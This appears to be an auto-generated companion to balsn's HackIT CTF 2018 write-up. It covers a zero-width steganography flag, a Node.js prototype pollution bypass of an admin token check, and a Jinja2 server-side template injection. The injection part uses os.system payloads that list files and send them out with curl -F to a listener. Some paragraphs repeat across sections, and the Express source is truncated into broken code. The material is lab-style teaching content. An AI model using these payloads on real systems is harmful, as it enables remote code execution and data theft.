# HackIT CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D8A492B23628845`
> Repository: balsn/ctf_writeup
> Original path: 20180908-hackitctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180908-hackitctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 20180908 Hackitctf
**Difficulty:** 

## Description

(bookgin) Actually, this should be a welcome challenge, but lots of teams find it not trivial. In the end the organizer releases 2 hints abount this welcome challenges, and directly indicates this is Zero Width Concept. lol The flag is encoded in Zero Width content with zwsp-steg-js.

## Concept

(bookgin) Actually, this should be a welcome challenge, but lots of teams find it not trivial. In the end the organizer releases 2 hints abount this welcome challenges, and directly indicates this is Zero Width Concept. lol The flag is encoded in Zero Width content with zwsp-steg-js.

## Objective

Reproduce the documented solution for HackIT CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Get Going
- Republic of Gayming
- Republic of Gayming (command 2)
- Republic of Gayming (command 3)

## Tools

curl, python

## Phases

### analysis: Get Going

(bookgin) Actually, this should be a welcome challenge, but lots of teams find it not trivial. In the end the organizer releases 2 hints abount this welcome challenges, and directly indicates this is Zero Width Concept. lol The flag is encoded in Zero Width content with zwsp-steg-js.

Documented artifact:
Welcome to the HackIT 2018 CTF, flag is somewhere here. ¯_(ツ)_/¯

<REDACTED_FLAG>

### analysis: Republic of Gayming

(unsolved, written by bookgin, thanks @chmodxxx) The source code: The main objective is to pass the condition: if(user.admintoken && req.query.querytoken && md5(user.admintoken) === req.query.querytoken) However, user = [] and there is no other operation which will modify the list. It seems impossible to pass this condition...... The most suspicious assignment is the operation of matrix, and we can control row,col and data. Ok but this is matrix not the user list. It has nothing to do with user

```javascript
const express = require('express')
var hbs = require('hbs');
var bodyParser = require('body-parser');
const md5 = require('md5');
var morganBody = require('morgan-body');
const app = express();
var user = []; //empty for now

var matrix = [];
for (var i = 0; i  {

	for (var i = 0; i  { 
	/*this is under development I guess ??*/

	if(user.admintoken && req.query.querytoken && md5(user.admintoken) === req.query.querytoken){
		res.send('Hey admin your flag is <REDACTED_FLAG>')
	} 
	else {
		res.status(403).send('Forbidden');
	}	
}
)

app.post('/api', (req, res) => {
	var client = req.body;
	var winner = null;
	matrix[client.row][client.col] = client.data;
	console.log(matrix);
	for(var i = 0; i  {
	console.log('app listening on port 3000!')
})
```

### analysis: Republic of Gayming (command 2)

(unsolved, written by bookgin, thanks @chmodxxx) The source code: The main objective is to pass the condition: if(user.admintoken && req.query.querytoken && md5(user.admintoken) === req.query.querytoken) However, user = [] and there is no other operation which will modify the list. It seems impossible to pass this condition...... The most suspicious assignment is the operation of matrix, and we can control row,col and data. Ok but this is matrix not the user list. It has nothing to do with user

```javascript
matrix[client.row][client.col] = client.data;
```

### analysis: Republic of Gayming (command 3)

(unsolved, written by bookgin, thanks @chmodxxx) The source code: The main objective is to pass the condition: if(user.admintoken && req.query.querytoken && md5(user.admintoken) === req.query.querytoken) However, user = [] and there is no other operation which will modify the list. It seems impossible to pass this condition...... The most suspicious assignment is the operation of matrix, and we can control row,col and data. Ok but this is matrix not the user list. It has nothing to do with user

```javascript
matrix['__proto__']['admintoken'] = "helloworld";
```

### analysis: Believer Case

(bookgin) After a few testing we can quickly identify the vulnerabilty: Server Side Template Injection. http://{target_ip}/{{3*3}} = 9 Next is to identify the backend. The error page of http://{target_ip}/a/b/c/ looks like Python Flask. Does the server use jinja2 to render the template? Yes, it can be confirmed by {{7*'7'}} resulting 7777777. Refer to this. However, the server will filter some words like mro,+, |,class ...., which makes RCE a little tricky. We first try to use g (flask.c

```bash
# list files
http://{target_ip}/{{url_for.__globals__.os.system("ls -all > /tmp/abc")}}
http://{target_ip}/{{url_for.__globals__.os.system("curl {target_ip}:12345 -F data=@/tmp/abc")}}
# get the flag
http://{target_ip}/{{url_for.__globals__.os.system("curl {target_ip}:12345 -F data=@flag_secret_file_910230912900891283")}}
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180908-hackitctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180908-hackitctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
